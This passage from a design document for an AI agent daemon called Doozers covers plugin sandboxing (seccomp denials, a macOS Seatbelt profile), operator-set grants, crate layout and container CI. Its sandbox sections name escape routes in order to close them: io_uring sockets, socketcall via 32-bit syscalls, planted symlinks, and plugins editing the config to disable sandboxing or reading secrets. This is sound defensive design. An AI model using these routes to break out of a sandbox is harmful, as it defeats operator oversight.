(`moby/profiles` `seccomp/default.json`), so common runtimes (glibc, Go, Node, Python) work
unchanged:

- Syscalls not on the list fail with `ENOSYS`, not `EPERM`. Runtimes probe newer syscalls and fall
  back only on `ENOSYS`; glibc 2.34 and later, for example, create threads with `clone3` and fall
  back to `clone`.
- The syscalls under "Denied" below, and `socket()` for families not granted, fail with `EPERM`.
- Only the native architecture. Other architectures (e.g. 32-bit `int 0x80` on x86-64) are killed,
  so `socketcall` can't bypass the rules.
- `socket()` only for granted families: none by default; `AF_INET`/`AF_INET6` when network is
  granted; `AF_UNIX` only with an explicit grant. `socketpair(AF_UNIX)` is always allowed (async
  runtimes use it).
- Denied: `io_uring_setup`, `io_uring_enter`, `io_uring_register` (io_uring can create and connect
  sockets without the `socket` syscall), `ptrace`, `process_vm_readv`/`writev`, `bpf`,
  `perf_event_open`, `userfaultfd`, `keyctl`, `add_key`, `request_key`, path-based `truncate` (below
  Landlock ABI 3), and System V IPC (`shm*`, `msg*`, `sem*`) and POSIX message queues (`mq_*`):
  Docker allows those because each container has its own IPC namespace, and the sandbox has none, so
  they would reach every same-user process's segments and queues.

### 12.3 macOS

A generated Seatbelt profile, applied by the trampoline through `sandbox-exec` (deprecated, but
still shipped and used by other agent CLIs). If the command disappears, the trampoline can call
`sandbox_init` directly.

- Deny by default. An allow-default profile leaves Mach services open: LaunchServices could open a
  URL in a browser outside the sandbox, making network-off meaningless.
- No Mach services at all: the allowlist is empty, because nothing plugins need requires one. DNS
  goes through mDNSResponder's Unix socket, and the SDK uses `rustls` with bundled roots, so plugins
  don't need the system trust daemon.
- Paths are written as real paths (`/private/var/folders/...`, `/private/tmp`). The writable roots
  (the data directory, `write` grants) can't be removed or replaced, and a launch whose grants
  resolve through a symbolic link inside a writable root is refused, so a plugin can't plant a link
  that redirects its next launch.
- `network` grants allow IP sockets, plus mDNSResponder's socket for name resolution, and no other
  Unix sockets; `unix` grants allow connecting to exactly the listed sockets.

### 12.4 Grants

Per launched instance, in `doozers.toml`, which only the operator writes (section 11.2):

```toml
sandbox = { network = ["tcp:443"], read = ["/opt/homebrew"], write = [] }
```

- `network = true` allows all outbound IP traffic (no listening on TCP); a list of ports restricts
  it where the kernel has Landlock ABI 4 or later.
- Config validation rejects any `read` or `write` grant that overlaps `DOOZERS_HOME` (other than the
  instance's own data directory) or the plugin directories. Otherwise a file-writing tool could edit
  `doozers.toml` (e.g. set `unsandboxed = true`) or read `secrets.toml`.
- `Describe` may list `requested_grants`. They're shown in `doozers status` to help the operator and
  never applied automatically.

Defaults:

| Resource    | Default                                                                                |
| ----------- | -------------------------------------------------------------------------------------- |
| Environment | Only `DOOZERS_*`, `PATH=/usr/bin:/bin`, `HOME` (the data dir), `TMPDIR` (inside the data dir), `LANG` |
| Read        | The plugin binary, system libraries, TLS certificates, DNS config                      |
| Write       | The plugin's data dir                                                                  |
| Network     | On for `provider` and `channel`; off for stdio toolsets unless granted                 |
| Unix sockets | None (section 7.4)                                                                    |

## 13. Internal implementation

Provisional; can be refactored freely.

### 13.1 Repository layout

| Path                          | Contents                                       |
| ----------------------------- | ---------------------------------------------- |
| `crates/doozers`              | Binary and CLI                                 |
| `crates/doozers-core`         | Orchestration, agent loop, routing, scheduling |
| `crates/doozers-types`        | Domain types and component traits              |
| `crates/doozers-proto`        | Generated gRPC code                            |
| `crates/doozers-plugin-sdk`   | Serves a trait implementation as a plugin      |
| `crates/doozers-store`        | SQLite and file access                         |
| `plugins/doozers-<type>-<name>` | First-party plugins                            |
| `proto/doozers/<package>/v1/` | `.proto` sources                               |
| `Dockerfile`                  | Container image (section 14.2)                 |

Rust edition 2024, stable toolchain.

### 13.2 Libraries

Core: `tokio`, `tonic`/`prost`, `axum`, `askama`, `rusqlite` (bundled, on a blocking pool), `serde`
with `toml`, `tracing`, `thiserror` in libraries and `anyhow` in the binary, `croner` for cron,
`notify` for config watching, `pulldown-cmark`, `landlock` and a seccomp filter crate on Linux,
`rustls` with bundled roots.

Core also: `rmcp` (MCP client). First-party toolset servers: `rmcp`. First-party plugins:
`whatsapp-rust` (WhatsApp), `twilight` (Discord). IRC and email libraries are chosen when those
plugins are built.

### 13.3 Core modules

| Module        | Responsibility                                                           |
| ------------- | ------------------------------------------------------------------------ |
| `plugin_host` | Launch, handshake, connect, supervise, restart; build adapters           |
| `mcp`         | MCP client: toolset instances, tool lists, calls, elicitation            |
| `registry`    | Instance name to trait object; prefixed tool and skill index             |
| `identity`    | Native identifier to user; pairing                                       |
| `router`      | Inbound event to (agent, session)                                        |
| `sessions`    | One running turn per session; inbox-backed queue; startup recovery       |
| `agent_loop`  | Prompt assembly, provider calls, tool policy and dispatch, compaction    |
| `scheduler`   | Jobs (config and runtime), feeding `sessions`                            |
| `blobs`       | Content-addressed store and plugin transfer                              |
| `store`       | SQLite and file access                                                   |
| `http`        | Web channel, admin pages, login                                          |
| `sandbox`     | The `doozers sandbox-exec` trampoline: Landlock, seccomp, Seatbelt       |
| `admin`       | `doozers.admin.v1` service                                               |

### 13.4 Logging

`tracing` throughout. Plugin stderr is captured line by line under a span per plugin instance. Trace
context is propagated in gRPC metadata. OpenTelemetry export later.

## 14. Build and packaging

### 14.1 Build

Cargo builds the whole repository: one workspace containing the core crates and the first-party
plugins. (Bazel may be added later.)

- Toolchain pinned to a stable release in `rust-toolchain.toml`; `Cargo.lock` committed.
- Protobuf code is generated by a `build.rs` in `doozers-proto` using `tonic-build`. It takes
  `protoc` from `PROTOC` if set, else from a vendored `protoc` crate, so building needs no system
  `protoc`.
- `doozers-plugin-sdk` is publishable to crates.io for third-party plugin authors.
- CI runs `cargo fmt --check`, `cargo clippy`, `cargo test --workspace`, and `buf lint` and
  `buf breaking` against the main branch. After the `buf` checks pass, alongside the Rust checks, it
  also builds the container image (section 14.2) and publishes it to the GitHub Container Registry.
- A snapshot test renders the system prompt and tool list for representative agent configs, so any
  change to the cached prompt prefix shows up in review.

### 14.2 Container image

A `Dockerfile` at the repository root builds a basic system: `doozers` plus the first-party plugins
meant for real use (the test-only echo channel plugin is left out).

- Runtime base: `debian:bookworm-slim` with `ca-certificates`, `tzdata`, and `tini`.
- `doozers` and the plugin binaries go in `/usr/local/bin/`, so plugin discovery finds them on
  `$PATH` (section 7.3) while `DOOZERS_HOME` stays a pure data volume.
- `DOOZERS_HOME=/data`, declared as a volume. Runs as a non-root `doozers` user (uid and gid 10001).
- Exposes port 8080. `doozers.toml` must set `http_listen = "0.0.0.0:8080"` for the port to be
  reachable.
- Entrypoint: `tini -- doozers`, with `CMD ["serve"]`, so the container runs `doozers serve` and
  arguments after the image name replace the subcommand. `tini` is PID 1: it forwards signals to
  `doozers` and reaps plugin descendants reparented to PID 1 when Doozers kills a plugin's process
  group, which `doozers` as PID 1 wouldn't.
- Multi-stage build. The build stage starts from the official `rust` image on Debian bookworm (the
  same glibc as the runtime image), installs the toolchain pinned in `rust-toolchain.toml`, and runs
  one `cargo build --release --locked` naming the daemon and each shipped plugin package. BuildKit
  cache mounts for the Cargo registry and `target/` keep builds incremental. The runtime stage
  copies only the binaries.
- `docker build .` works on any machine with Docker; nothing is built on the host first.
- `.dockerignore` is an allowlist of what the build reads (the workspace manifests, lockfile,
  toolchain file, `crates/`, `plugins/`, `proto/`, and the license files), so `target/`, `.jj/`,
  `spikes/`, and the docs stay out.

CI publishes the image to `ghcr.io/jennings/doozers` from every push to the main branch, tagged
`latest`, and from every pull request in the repository (not from forks), tagged `pr-<number>`. It
builds for `linux/amd64` only (an arm64 build under QEMU emulation is too slow; a native arm64
runner can add it later). Before pushing, it smoke-tests the image: the binaries run, and
`doozers serve` starts on a fresh `/data` volume with the HTTP port reachable and the sandbox
startup check passing (section 12.1).

The plugin sandbox works inside the container: Docker's default seccomp profile allows the
`landlock_*` and `seccomp` syscalls (checked in `moby/profiles` `seccomp/default.json`). The host
kernel must still have Landlock enabled `[INFERENCE: not checked for Docker Desktop's VM kernel]`;
the startup check (section 12.1) reports it if not.

Later: a `minimal` image with only `doozers` and its built-in components, no plugins. The Dockerfile
will gain a second final stage for it.
